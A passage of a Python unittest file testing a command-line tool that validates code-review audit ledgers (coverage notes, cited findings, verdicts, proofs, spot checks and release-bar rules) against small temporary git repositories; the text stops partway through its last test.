#!/usr/bin/env python3
"""Tests for skills/audit-receipts/scripts/audit.py and the modules beside it, run as a command the way the skill runs it.
Each one builds a small git repo in a temp folder.

    python3 evals/audit-receipts/test_audit.py
"""

import json
import os
import re
import shutil
import subprocess
import sys

sys.dont_write_bytecode = True
import tempfile
import textwrap
import time
import unittest
from pathlib import Path

SCRIPT = Path(__file__).resolve().parents[2] / "skills" / "audit-receipts" / "scripts" / "audit.py"
if str(SCRIPT.parent) not in sys.path:
    sys.path.insert(0, str(SCRIPT.parent))

ORDERS = textwrap.dedent(
    """\
    def create_order(customer, fee):
        order = find(customer)
        total = order.total + fee
        return total


    def refund(order, amount):
        if amount > order.total:
            raise ValueError("refund larger than order")
        return order.total - amount
    """
)


def run(args, cwd):
    result = subprocess.run([sys.executable, str(SCRIPT), *args], cwd=cwd, capture_output=True, text=True, check=False)
    return result.returncode, result.stdout + result.stderr


class Repo:
    def __init__(self, files):
        self.dir = tempfile.TemporaryDirectory()
        self.root = Path(self.dir.name)
        for path, text in files.items():
            (self.root / path).parent.mkdir(parents=True, exist_ok=True)
            (self.root / path).write_text(text, encoding="utf-8")
        env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com"}
        for command in (["git", "init", "-q"], ["git", "add", "."], ["git", "commit", "-q", "-m", "init"]):
            subprocess.run(command, cwd=self.root, check=True, env=env, capture_output=True)
        self.audit = self.root / "audits" / "a"

    def scope(self, *extra):
        return run(["scope", "--out", str(self.audit), *extra], self.root)

    def write(self, name, text):
        path = self.audit / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(textwrap.dedent(text), encoding="utf-8")

    def append(self, name, text):
        path = self.audit / name
        path.parent.mkdir(parents=True, exist_ok=True)
        with open(path, "a", encoding="utf-8") as handle:
            handle.write(textwrap.dedent(text))

    def commit(self, files):
        for path, text in files.items():
            (self.root / path).parent.mkdir(parents=True, exist_ok=True)
            (self.root / path).write_text(text, encoding="utf-8")
        env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com"}
        for command in (["git", "add", *files], ["git", "commit", "-q", "-m", "change"]):
            subprocess.run(command, cwd=self.root, check=True, env=env, capture_output=True)

    def check(self):
        return run(["check", str(self.audit)], self.root)

    def spots(self):
        code, out = run(["spots", str(self.audit)], self.root)
        return [p for row in out.splitlines() for p in row.split(": ", 1)[1].split()]

    def close(self):
        self.dir.cleanup()


def complete_ledger(repo):
    """A ledger that should pass: one confirmed finding at the bar with proof, every file noted and spot-checked."""
    repo.write(
        "notes/S1.txt",
        """\
        Some prose the reviewer wrote around its lines.
        FILE src/orders.py: creates orders and refunds; checked the fee path, refunds over the total, a missing order; S1-1
        FILE src/util.py: a single helper that doubles a number; checked callers and the return value
        FIND S1-1 src/orders.py:3 bar bug: a first order has no total, so adding the fee raises and the order fails
        CITE S1-1 src/orders.py:3: total = order.total + fee
        FIX S1-1: default the total to 0 in find()
        """,
    )
    spot_lines = "\n".join(f"SPOT {p}: accurate: the note matches what the file does" for p in repo.spots())
    repo.write(
        "verify/S1.txt",
        "VERDICT S1-1 Confirmed: ran create_order for a new customer in a temp copy and it raised AttributeError\n"
        "PROOF S1-1: python -c \"create_order(new, 1)\" raised AttributeError: 'NoneType' object has no attribute 'total'\n"
        + spot_lines
        + "\n",
    )
    repo.write(
        "lead.txt",
        """\
        MODE quick
        SCORE orders 7/10: S1-1 breaks every first order
        SUMMARY: one bug at the bar breaks first orders
        """,
    )


class AuditTests(unittest.TestCase):
    def setUp(self):
        self.repo = Repo({"src/orders.py": ORDERS, "src/util.py": "def double(x):\n    return x * 2\n", "package-lock.json": "{}\n"})
        code, out = self.repo.scope()
        self.assertEqual(code, 0, out)

    def tearDown(self):
        self.repo.close()

    def test_scope_lists_text_files_and_excludes_lock_files(self):
        scope = (self.repo.audit / "scope.tsv").read_text()
        self.assertIn("S1\tsrc/orders.py\t10", scope)
        self.assertIn("excluded\tpackage-lock.json", scope)
        self.assertIn("# commit ", scope)

    def test_complete_ledger_passes_and_report_reconciles(self):
        complete_ledger(self.repo)
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        self.assertIn("PASS", out)
        code, out = run(["report", str(self.repo.audit)], self.repo.root)
        self.assertEqual(code, 0, out)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertIn("## At the release bar (1)", report)
        self.assertIn("S1-1", report)
        self.assertIn("1 findings raised", report)

    def test_file_without_a_note_is_not_covered(self):
        complete_ledger(self.repo)
        notes = (self.repo.audit / "notes/S1.txt").read_text().replace("FILE src/util.py", "# FILE src/util.py")
        (self.repo.audit / "notes/S1.txt").write_text(notes)
        code, out = self.repo.check()
        self.assertEqual(code, 1)
        self.assertIn("NOT COVERED  S1 src/util.py", out)

    def test_thin_note_is_rejected(self):
        complete_ledger(self.repo)
        notes = (self.repo.audit / "notes/S1.txt").read_text().replace("a single helper that doubles a number; checked callers and the return value", "fine")
        (self.repo.audit / "notes/S1.txt").write_text(notes)
        code, out = self.repo.check()
        self.assertIn("THIN NOTE    src/util.py", out)

    def test_quote_not_in_file_fails(self):
        complete_ledger(self.repo)
        notes = (self.repo.audit / "notes/S1.txt").read_text().replace("total = order.total + fee", "total = order.amount + fee")
        (self.repo.audit / "notes/S1.txt").write_text(notes)
        code, out = self.repo.check()
        self.assertIn("BAD CITE     S1-1 src/orders.py:3: that text isn't in the file", out)

    def test_quote_at_wrong_line_fails(self):
        complete_ledger(self.repo)
        notes = (self.repo.audit / "notes/S1.txt").read_text().replace("CITE S1-1 src/orders.py:3", "CITE S1-1 src/orders.py:9")
        (self.repo.audit / "notes/S1.txt").write_text(notes)
        code, out = self.repo.check()
        self.assertIn("the quote is at line 3, not 9", out)

    def test_citation_reads_the_scoped_commit_not_later_edits(self):
        complete_ledger(self.repo)
        (self.repo.root / "src/orders.py").write_text("# rewritten\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_finding_without_verdict_fails(self):
        complete_ledger(self.repo)
        (self.repo.audit / "verify/S1.txt").write_text("\n".join(f"SPOT {p}: accurate: the note matches the file" for p in self.repo.spots()))
        code, out = self.repo.check()
        self.assertIn("NO VERDICT   S1-1", out)

    def test_refuted_needs_quoted_disproof(self):
        complete_ledger(self.repo)
        verify = (self.repo.audit / "verify/S1.txt").read_text()
        verify = verify.replace("VERDICT S1-1 Confirmed: ran create_order for a new customer in a temp copy and it raised AttributeError", "VERDICT S1-1 Refuted: callers never pass a new customer today")
        (self.repo.audit / "verify/S1.txt").write_text(verify)
        (self.repo.audit / "lead.txt").write_text("SCORE orders 10/10: nothing found\nSUMMARY: fine\n")
        code, out = self.repo.check()
        self.assertIn("NO DISPROOF  S1-1", out)

    def test_refuted_with_real_disproof_passes(self):
        self.repo.write(
            "notes/S1.txt",
            """\
            FILE src/orders.py: creates orders and refunds; checked refunds over the total; S1-1
            FILE src/util.py: a single helper that doubles a number; checked callers and the return value
            FIND S1-1 src/orders.py:10 high bug: a refund larger than the order gives a negative total
            CITE S1-1 src/orders.py:10: return order.total - amount
            """,
        )
        spot_lines = "\n".join(f"SPOT {p}: accurate: the note matches what the file does" for p in self.repo.spots())
        self.repo.write(
            "verify/S1.txt",
            "VERDICT S1-1 Refuted: refund() raises before subtracting when the amount is larger\n"
            "REFUTE S1-1 src/orders.py:8: if amount > order.total:\n" + spot_lines + "\n",
        )
        self.repo.write("lead.txt", "MODE quick\nSCORE orders 10/10: nothing found above nit\nSUMMARY: healthy\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_bar_finding_needs_proof(self):
        complete_ledger(self.repo)
        verify = "\n".join(row for row in (self.repo.audit / "verify/S1.txt").read_text().splitlines() if not row.startswith("PROOF"))
        (self.repo.audit / "verify/S1.txt").write_text(verify)
        code, out = self.repo.check()
        self.assertIn("BAR UNPROVEN S1-1", out)

    def test_likely_bar_finding_is_unproven(self):
        complete_ledger(self.repo)
        verify = (self.repo.audit / "verify/S1.txt").read_text().replace("VERDICT S1-1 Confirmed", "VERDICT S1-1 Likely")
        (self.repo.audit / "verify/S1.txt").write_text(verify)
        code, out = self.repo.check()
        self.assertIn("BAR UNPROVEN S1-1", out)

    def test_overstated_must_lower_the_severity(self):
        complete_ledger(self.repo)
        verify = (self.repo.audit / "verify/S1.txt").read_text().replace("VERDICT S1-1 Confirmed: ran", "VERDICT S1-1 Overstated: ran")
        (self.repo.audit / "verify/S1.txt").write_text(verify + "SEVERITY S1-1 bar: still bad\n")
        code, out = self.repo.check()
        self.assertIn("NOT LOWER    S1-1", out)

    def test_overstated_with_lower_severity_passes_and_drops_from_bar(self):
        complete_ledger(self.repo)
        verify = (self.repo.audit / "verify/S1.txt").read_text().replace("VERDICT S1-1 Confirmed: ran", "VERDICT S1-1 Overstated: ran")
        (self.repo.audit / "verify/S1.txt").write_text(verify + "SEVERITY S1-1 medium: only new customers, and they retry\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        run(["report", str(self.repo.audit)], self.repo.root)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertIn("## Medium (1)", report)
        self.assertIn("lowered from bar", report)

    def test_missing_spot_check_fails(self):
        complete_ledger(self.repo)
        edit(self.repo, "lead.txt", "MODE quick", "MODE standard\nBAR default")
        verify = "\n".join(row for row in (self.repo.audit / "verify/S1.txt").read_text().splitlines() if not row.startswith("SPOT"))
        (self.repo.audit / "verify/S1.txt").write_text(verify)
        code, out = self.repo.check()
        self.assertIn("NEED SPOT", out)

    def test_wrong_spot_check_fails(self):
        complete_ledger(self.repo)
        edit(self.repo, "lead.txt", "MODE quick", "MODE standard\nBAR default")
        verify = (self.repo.audit / "verify/S1.txt").read_text().replace(": accurate:", ": wrong:", 1)
        (self.repo.audit / "verify/S1.txt").write_text(verify)
        code, out = self.repo.check()
        self.assertIn("SPOT WRONG", out)

    def test_score_must_name_findings_and_not_refuted_ones(self):
        complete_ledger(self.repo)
        (self.repo.audit / "lead.txt").write_text("SCORE orders 7/10: it felt messy\nSUMMARY: ok\n")
        code, out = self.repo.check()
        self.assertIn("SCORE REASON orders: name the finding IDs", out)
        (self.repo.audit / "lead.txt").write_text("SCORE orders 7/10: S9-9 is bad\nSUMMARY: ok\n")
        code, out = self.repo.check()
        self.assertIn("S9-9 isn't a finding", out)

    def test_duplicate_merges_into_one_entry_and_still_counts(self):
        complete_ledger(self.repo)
        self.repo.write(
            "notes/F1.txt",
            """\
            FILE src/orders.py: traced the order flow from create_order through find(); S1-1 again as F1-1
            FIND F1-1 src/orders.py:3 high bug: the fee is added to a missing total for new customers
            CITE F1-1 src/orders.py:3: total = order.total + fee
            """,
        )
        self.repo.append("lead.txt", "DUP F1-1 of S1-1\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        run(["report", str(self.repo.audit)], self.repo.root)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertIn("Also raised as: F1-1", report)
        self.assertIn("2 findings raised, 1 merged as duplicates", report)

    def test_same_id_twice_is_rejected(self):
        complete_ledger(self.repo)
        self.repo.write("notes/S1-b.txt", "FIND S1-1 src/util.py:2 low readability: name is vague\nCITE S1-1 src/util.py:2: return x * 2\n")
        code, out = self.repo.check()
        self.assertIn("DUPLICATE ID S1-1", out)

    def test_decision_needs_evidence(self):
        complete_ledger(self.repo)
        self.repo.append("lead.txt", "DECISION D-1 src/util.py:1: doubling should be tripling\n")
        code, out = self.repo.check()
        self.assertIn("NO EVIDENCE  D-1", out)

    def test_report_refuses_an_incomplete_ledger_unless_forced(self):
        code, out = run(["report", str(self.repo.audit)], self.repo.root)
        self.assertEqual(code, 1)
        code, out = run(["report", "--force", str(self.repo.audit)], self.repo.root)
        self.assertEqual(code, 0, out)
        self.assertIn("Incomplete", (self.repo.audit / "REPORT.md").read_text())

    def test_exclude_pattern_leaves_files_out_with_the_reason(self):
        code, out = self.repo.scope("--exclude", "src/util.py")
        scope = (self.repo.audit / "scope.tsv").read_text()
        self.assertIn("excluded\tsrc/util.py\t0\t0\texcluded with --exclude src/util.py", scope)


def standard_ledger(repo):
    """A Standard-mode ledger that should pass: a bar, a flow, area health, a lesson and a recheck."""
    repo.write("map.md", "# Map\n\n## Flows\n\n- F1. Can a new customer's first order fail?\n")
    repo.write(
        "notes/S1-a.txt",
        """\
        FILE src/orders.py: creates orders and refunds; checked the fee path, refunds over the total; S1-1, S1-3
        FILE src/util.py: a single helper that doubles a number; checked callers and the return value; S1-2
        FIND S1-1 src/orders.py:3 bar bug: a first order has no total, so adding the fee raises and the order fails
        CITE S1-1 src/orders.py:3: total = order.total + fee
        BARPOINT S1-1 B-1: a valid new customer can't place an order
        FIND S1-2 src/util.py:2 low readability: the helper's name doesn't say what it doubles
        CITE S1-2 src/util.py:2: return x * 2
        FIND S1-3 src/orders.py:9 low readability: the error doesn't say the order or the amount
        CITE S1-3 src/orders.py:9: raise ValueError("refund larger than order")
        """,
    )
    repo.write(
        "notes/S1-b.txt",
        """\
        FILE src/orders.py: read in reverse; create_order adds a fee to the order total, refund raises past the total; S1-1 again
        FILE src/util.py: double(x) returns twice its input; one caller, nothing else to check
        """,
    )
    repo.write(
        "notes/F1.txt",
        """\
        FILE src/orders.py: followed create_order into find() for a customer with no orders; S1-1 again
        """,
    )
    repo.write("notes/SYS.txt", "FILE src/orders.py: depends on nothing else in src; checked package boundaries and cycles\n")
    spot_lines = "\n".join(f"SPOT {p}: accurate: the note matches what the file does" for p in repo.spots())
    repo.write(
        "verify/S1.txt",
        "VERDICT S1-1 Confirmed: ran create_order for a new customer in a temp copy and it raised AttributeError\n"
        "PROOF S1-1: python -c \"create_order(new, 1)\" raised AttributeError\n"
        "VERDICT S1-2 Confirmed: the name is double and the docstring is missing\n"
        "VERDICT S1-3 Confirmed: the message names neither the order nor the amount\n" + spot_lines + "\n",
    )
    repo.write(
        "lead.txt",
        """\
        MODE standard
        BAR B-1: no valid customer is ever stopped from ordering (docs/RELEASE.md:3)
        SWEPT S1-1: grep "\\.total +" in src -> only orders.py:3
        SWEPT S1-2 S1-3: names and messages without their value, read every def and raise in src -> no more
        LESSON L-1: names and messages that don't say what they hold; findings S1-2, S1-3; existing rule none; guard rule: name the value and the input in every error
        PRIOR S1-9: fixed: refund now checks the amount at src/orders.py:8
        AREA orders blocked solid: S1-1 breaks every first order; S1-2 and S1-3 are minor readability debt
        SUMMARY: one bug at the bar breaks first orders
        """,
    )


def edit(repo, name, old, new):
    path = repo.audit / name
    text = path.read_text()
    assert old in text, old
    path.write_text(text.replace(old, new))


class LedgerTests(unittest.TestCase):
    def setUp(self):
        self.repo = Repo({"src/orders.py": ORDERS, "src/util.py": "def double(x):\n    return x * 2\n"})
        code, out = self.repo.scope()
        self.assertEqual(code, 0, out)
        standard_ledger(self.repo)

    def tearDown(self):
        self.repo.close()

    def test_standard_ledger_passes(self):
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_a_standard_ledger_without_a_system_reviewer_passes_but_deep_requires_sys(self):
        (self.repo.audit / "notes/SYS.txt").unlink()
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        edit(self.repo, "lead.txt", "MODE standard", "MODE deep")
        code, out = self.repo.check()
        self.assertEqual(code, 1, out)
        self.assertIn("NO RETURN    SYS", out)

    def test_check_reads_only_its_own_files(self):
        self.repo.write("for-verifier/S1.txt", "FIND S1-1 src/orders.py:3 bar bug: copied for the verifier\nFIND broken line\n")
        self.repo.write("lead-draft.txt", "FIND S1-1 src/orders.py:3 bar bug: a draft\n")
        self.repo.write("notes/old/S1.txt", "FIND S1-1 src/orders.py:3 bar bug: an older copy\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_missing_returns_are_listed_first(self):
        (self.repo.audit / "notes/F1.txt").unlink()
        (self.repo.audit / "notes/S1-a.txt").unlink()
        code, out = self.repo.check()
        self.assertEqual(code, 1)
        rows = out.splitlines()
        self.assertTrue(rows[0].startswith("NO RETURN    S1"), out)
        self.assertTrue(rows[1].startswith("NO RETURN    F1"), out)

    def test_a_slice_with_reader_a_needs_reader_b(self):
        (self.repo.audit / "notes/S1-b.txt").unlink()
        code, out = self.repo.check()
        self.assertEqual(code, 1)
        self.assertIn("NO RETURN    S1-b: no notes file; start slice S1's reader b, reading reversed", out)
        self.assertNotIn("NO RETURN    S1-a", out)

    def test_one_reviewer_per_slice_is_the_default(self):
        (self.repo.audit / "notes/S1-a.txt").rename(self.repo.audit / "notes/S1.txt")
        (self.repo.audit / "notes/S1-b.txt").unlink()
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_quick_needs_one_reviewer_per_slice(self):
        edit(self.repo, "lead.txt", "MODE standard", "MODE quick")
        (self.repo.audit / "notes/S1-a.txt").rename(self.repo.audit / "notes/S1.txt")
        (self.repo.audit / "notes/S1-b.txt").unlink()
        code, out = self.repo.check()
        self.assertNotIn("NO RETURN", out)

    def test_deep_needs_two_readers_on_a_hotspot_slice(self):
        edit(self.repo, "lead.txt", "MODE standard", "MODE deep")

        def mark_hot(path):
            rows = (self.repo.audit / "scope.tsv").read_text().splitlines()
            rows = [r.rsplit("\t", 1)[0] + ("\thot" if r.startswith(f"S1\t{path}\t") else "\t") if r.startswith("S1\t") else r for r in rows]
            (self.repo.audit / "scope.tsv").write_text("\n".join(rows) + "\n")

        # Non-hotspot slice in Deep mode needs only one reviewer.
        mark_hot(None)
        (self.repo.audit / "notes/S1-a.txt").rename(self.repo.audit / "notes/S1.txt")
        (self.repo.audit / "notes/S1-b.txt").unlink()
        code, out = self.repo.check()
        self.assertNotIn("NO RETURN", out)
        # Hotspot slice in Deep mode needs readers a and b (no longer c by default).
        mark_hot("src/orders.py")
        code, out = self.repo.check()
        self.assertIn("NO RETURN    S1-a", out)
        self.assertIn("NO RETURN    S1-b: no notes file; start slice S1's reader b, reading reversed", out)
        self.assertNotIn("NO RETURN    S1-c", out)
        # Adding a third reader (-c) requires a and b alongside it.
        self.repo.write("notes/S1-c.txt", "FILE src/orders.py: read largest first; checked totals and refunds\n")
        (self.repo.audit / "notes/S1.txt").rename(self.repo.audit / "notes/S1-a.txt")
        code, out = self.repo.check()
        self.assertIn("NO RETURN    S1-b", out)
        self.assertNotIn("NO RETURN    S1-a", out)
        self.assertNotIn("NO RETURN    S1-c", out)

    def test_an_empty_notes_file_is_no_return(self):
        (self.repo.audit / "notes/F1.txt").write_text("\n")
        code, out = self.repo.check()
        self.assertIn("NO RETURN    F1", out)

    def test_area_health_validation_and_binary_release_gate(self):
        # Blocked without a verified bar finding fails.
        edit(self.repo, "lead.txt", "AREA orders blocked solid: S1-1 breaks every first order; S1-2 and S1-3 are minor readability debt", "AREA orders blocked solid: S1-2 is minor readability debt")
        code, out = self.repo.check()
        self.assertIn("AREA REASON  orders: marked blocked without naming a verified release-bar finding", out)
        # All-ready while a verified bar finding exists fails.
        edit(self.repo, "lead.txt", "AREA orders blocked solid: S1-2 is minor readability debt", "AREA orders ready strong: looks good")
        code, out = self.repo.check()
        self.assertIn("AREA GATE    verified release-bar finding(s) exist (S1-1)", out)
        # Duplicate area names fail.
        self.repo.append("lead.txt", "AREA orders blocked solid: S1-1 breaks first order\n")
        code, out = self.repo.check()
        self.assertIn("DUP AREA     orders", out)

    def test_score_rejects_unverified_and_nits_and_accepts_point_zero(self):
        edit(self.repo, "lead.txt", "AREA orders blocked solid: S1-1 breaks every first order; S1-2 and S1-3 are minor readability debt", "SCORE orders 8.0/10: S1-1 breaks first order")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        edit(self.repo, "verify/S1.txt", "VERDICT S1-2 Confirmed: the name is double and the docstring is missing", "VERDICT S1-2 Unverified: could not verify name convention")
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-1;")
        edit(self.repo, "lead.txt", "SCORE orders 8.0/10: S1-1 breaks first order", "SCORE orders 8.0/10: S1-2 is unverified")
        code, out = self.repo.check()
        self.assertIn("SCORE REASON orders: S1-2 is unverified", out)
        edit(self.repo, "notes/S1-a.txt", "FIND S1-3 src/orders.py:9 low readability:", "FIND S1-3 src/orders.py:9 nit readability:")
        edit(self.repo, "lead.txt", "SCORE orders 8.0/10: S1-2 is unverified", "SCORE orders 9.0/10: S1-3 is a nit")
        code, out = self.repo.check()
        self.assertIn("SCORE REASON orders: S1-3 is a nit", out)

    def test_flow_file_note_cannot_mask_missing_slice_coverage(self):
        edit(self.repo, "notes/S1-a.txt", "FILE src/orders.py: creates orders and refunds; checked the fee path, refunds over the total; S1-1, S1-3\n", "")
        edit(self.repo, "notes/S1-b.txt", "FILE src/orders.py: read in reverse; create_order adds a fee to the order total, refund raises past the total; S1-1 again\n", "")
        # notes/F1.txt still has FILE src/orders.py, but slice S1 never noted it.
        code, out = self.repo.check()
        self.assertEqual(code, 1, out)
        self.assertIn("NOT COVERED  S1 src/orders.py", out)

    def test_prior_tsv_enforces_prior_lines_in_lead(self):
        self.repo.write("prior.tsv", "# from old\nid\tpath\tline\tseverity\tclaim\nS1-9\tsrc/orders.py\t8\tbar\told fixed bug\nS2-4\tsrc/util.py\t1\thigh\told unverified bug\n")
        code, out = self.repo.check()
        self.assertEqual(code, 1, out)
        self.assertIn("NO PRIOR     S2-4 (high)", out)
        self.repo.append("lead.txt", "PRIOR S2-4: fixed: helper now checks input\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_dup_cannot_bury_higher_severity_or_point_at_refuted(self):
        self.repo.append("notes/F1.txt", "FIND F1-9 src/orders.py:3 bar bug: critical crash on first order\nCITE F1-9 src/orders.py:3: total = order.total + fee\n")
        self.repo.append("lead.txt", "DUP F1-9 of S1-2\n")
        code, out = self.repo.check()
        self.assertIn("BAD DUP      F1-9: bar finding cannot be merged into lower-severity S1-2", out)
        edit(self.repo, "verify/S1.txt", "VERDICT S1-2 Confirmed: the name is double and the docstring is missing", "VERDICT S1-2 Refuted: double is clear from its body\nREFUTE S1-2 src/util.py:2: return x * 2")
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-1;")
        edit(self.repo, "lead.txt", "AREA orders blocked solid: S1-1 breaks every first order; S1-2 and S1-3 are minor readability debt", "AREA orders blocked solid: S1-1 breaks every first order")
        code, out = self.repo.check()
        self.assertIn("BAD DUP      F1-9: cannot mark duplicate of Refuted finding S1-2", out)

    def test_check_runs_outside_repo_via_pinned_repo_root(self):
        code, out = run(["check", str(self.repo.audit)], Path("/tmp"))
        self.assertEqual(code, 0, out)

    def test_trailing_backtick_in_cite_is_not_corrupted(self):
        self.repo.commit({"src/tpl.ts": "export const greet = (x: string) => `hi ${x}`\n"})
        self.repo.scope()
        standard_ledger(self.repo)
        self.repo.append("notes/S1-a.txt", "FILE src/tpl.ts: formats greeting string with template literal; checked escaping\nFIND S1-9 src/tpl.ts:1 medium security: unescaped greeting template\nCITE S1-9 src/tpl.ts:1: export const greet = (x: string) => `hi ${x}`\n")
        self.repo.append("verify/S1.txt", "VERDICT S1-9 Confirmed: direct template interpolation\n")
        spot_lines = "\n".join(f"SPOT {p}: accurate: matches file content cleanly" for p in self.repo.spots())
        self.repo.append("verify/S1.txt", spot_lines + "\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_bar_finding_must_name_its_point(self):
        edit(self.repo, "notes/S1-a.txt", "BARPOINT S1-1 B-1: a valid new customer can't place an order\n", "")
        code, out = self.repo.check()
        self.assertIn("BAR UNNAMED  S1-1", out)

    def test_bar_point_must_be_a_bar_line(self):
        edit(self.repo, "notes/S1-a.txt", "BARPOINT S1-1 B-1:", "BARPOINT S1-1 B-7:")
        code, out = self.repo.check()
        self.assertIn("BAD BARPOINT S1-1: B-7 isn't one of the BAR lines", out)

    def test_standard_mode_needs_a_bar(self):
        edit(self.repo, "lead.txt", "BAR B-1: no valid customer is ever stopped from ordering (docs/RELEASE.md:3)\n", "")
        code, out = self.repo.check()
        self.assertIn("NO BAR", out)
        self.repo.append("lead.txt", "BAR default\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_quick_mode_needs_no_bar(self):
        edit(self.repo, "lead.txt", "BAR B-1: no valid customer is ever stopped from ordering (docs/RELEASE.md:3)\n", "")
        edit(self.repo, "lead.txt", "MODE standard", "MODE quick")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_mode_is_required(self):
        edit(self.repo, "lead.txt", "MODE standard\n", "")
        code, out = self.repo.check()
        self.assertIn("NO MODE", out)
        self.repo.append("lead.txt", "MODE thorough\n")
        code, out = self.repo.check()
        self.assertIn("BAD MODE", out)

    def test_a_library_quote_is_checked_against_the_installed_copy(self):
        lib = self.repo.root / "node_modules" / "mailer"
        lib.mkdir(parents=True)
        (lib / "package.json").write_text('{"name": "mailer", "version": "1.2.3"}\n')
        (lib / "dist").mkdir()
        (lib / "dist" / "conn.js").write_text("const a = 1;\nconst err = new Error('Connection closed');\n")
        self.repo.append("notes/S1-a.txt", "CITE S1-1 mailer@1.2.3 dist/conn.js:2: const err = new Error('Connection closed');\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        self.assertNotIn("UNCHECKED", out)
        self.repo.append("notes/S1-a.txt", "CITE S1-1 mailer@1.2.3 dist/conn.js:2: text that isn't there\n")
        code, out = self.repo.check()
        self.assertIn("BAD CITE     S1-1 mailer@1.2.3 dist/conn.js:2: that text isn't in the file", out)

    def test_a_library_quote_without_an_installed_copy_is_kept_and_marked_unchecked(self):
        self.repo.append("notes/S1-a.txt", "CITE S1-2 @scope/auth@1.7.23 dist/api/index.mjs:88: const pluginEndpoints = options.plugins\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        self.assertIn("UNCHECKED    @scope/auth@1.7.23 dist/api/index.mjs", out)
        code, _ = run(["report", str(self.repo.audit)], self.repo.root)
        self.assertEqual(code, 0)
        self.assertIn("not checked against the code", (self.repo.audit / "REPORT.md").read_text())

    def test_file_lines_may_say_which_lines_were_read(self):
        edit(self.repo, "notes/S1-a.txt", "FILE src/util.py:", "FILE src/util.py (lines 1-2):")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_a_note_on_a_file_outside_the_scope_is_ignored(self):
        self.repo.append("notes/F1.txt", "FILE Dockerfile: followed the start command into the image; nothing to raise\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_partly_accurate_spot_passes_and_partly_wrong_fails(self):
        path = self.repo.spots()[0]
        edit(self.repo, "verify/S1.txt", f"SPOT {path}: accurate:", f"SPOT {path}: partly accurate:")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        edit(self.repo, "verify/S1.txt", f"SPOT {path}: partly accurate:", f"SPOT {path}: partly wrong:")
        code, out = self.repo.check()
        self.assertIn("SPOT WRONG", out)

    def test_every_verified_bar_high_finding_says_what_was_swept_and_gate_is_bar_only(self):
        # Add a verified medium and verified high finding to test exact sweep severity boundaries.
        self.repo.append(
            "notes/S1-a.txt",
            "FIND S1-4 src/orders.py:8 high bug: refund allows negative amount\n"
            "CITE S1-4 src/orders.py:8: if amount > order.total:\n"
            "FIND S1-5 src/orders.py:10 medium bug: floating point subtraction\n"
            "CITE S1-5 src/orders.py:10: return order.total - amount\n",
        )
        self.repo.append(
            "verify/S1.txt",
            "VERDICT S1-4 Confirmed: refund(-5) increases order.total\n"
            "VERDICT S1-5 Confirmed: floats lose cents precision\n",
        )
        # Removing low findings from SWEPT passes, and medium (S1-5) needs no SWEPT, while high (S1-4) does.
        edit(self.repo, "lead.txt", "SWEPT S1-2 S1-3: names and messages without their value, read every def and raise in src -> no more\n", "")
        code, out = self.repo.check()
        self.assertEqual(code, 1, out)
        self.assertIn("NOT SWEPT    S1-4", out)
        self.assertNotIn("NOT SWEPT    S1-5", out)
        self.assertNotIn("NOT SWEPT    S1-2", out)
        # In MODE gate, no sweep wave is required by default (fast 2-wave pre-release gate).
        edit(self.repo, "lead.txt", "MODE standard", "MODE gate")
        edit(self.repo, "lead.txt", 'SWEPT S1-1: grep "\\.total +" in src -> only orders.py:3\n', "")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        self.assertNotIn("NOT SWEPT", out)

    def test_swept_says_what_it_found(self):
        edit(self.repo, "lead.txt", "-> only orders.py:3", "only orders.py:3")
        code, out = self.repo.check()
        self.assertEqual(code, 1, out)
        self.assertIn("BAD SWEPT    S1-1", out)

    def test_swept_lines_from_the_sweep_agent_count(self):
        edit(self.repo, "lead.txt", "SWEPT S1-2 S1-3:", "Moved:")
        self.repo.write("notes/SWEEP.txt", "SWEPT S1-2 S1-3: names and messages without their value, read every def and raise in src -> no more\n")
        code, out = self.repo.check()
        self.assertNotIn("NOT SWEPT", out)
        self.assertNotIn("NO RETURN", out)

    def test_findings_from_parallel_sweep_agents_need_no_sweep_of_their_own(self):
        self.repo.append("notes/SWEEP-2.txt", "FIND P2-1 src/orders.py:10 low readability: the refund message doesn't name the amount\nCITE P2-1 src/orders.py:10: return order.total - amount\nLIKE P2-1 S1-3\n")
        self.repo.append("verify/SWEEP.txt", "VERDICT P2-1 Confirmed: the message at line 9 names neither the order nor the amount\n")
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-2, S1-3, P2-1;")
        code, out = self.repo.check()
        self.assertNotIn("NOT SWEPT    P2-1", out)
        self.assertEqual(code, 0, out)

    def test_quick_mode_needs_no_sweep(self):
        edit(self.repo, "lead.txt", "MODE standard", "MODE quick")
        edit(self.repo, "lead.txt", "SWEPT S1-2 S1-3:", "SWEPT S1-3:")
        code, out = self.repo.check()
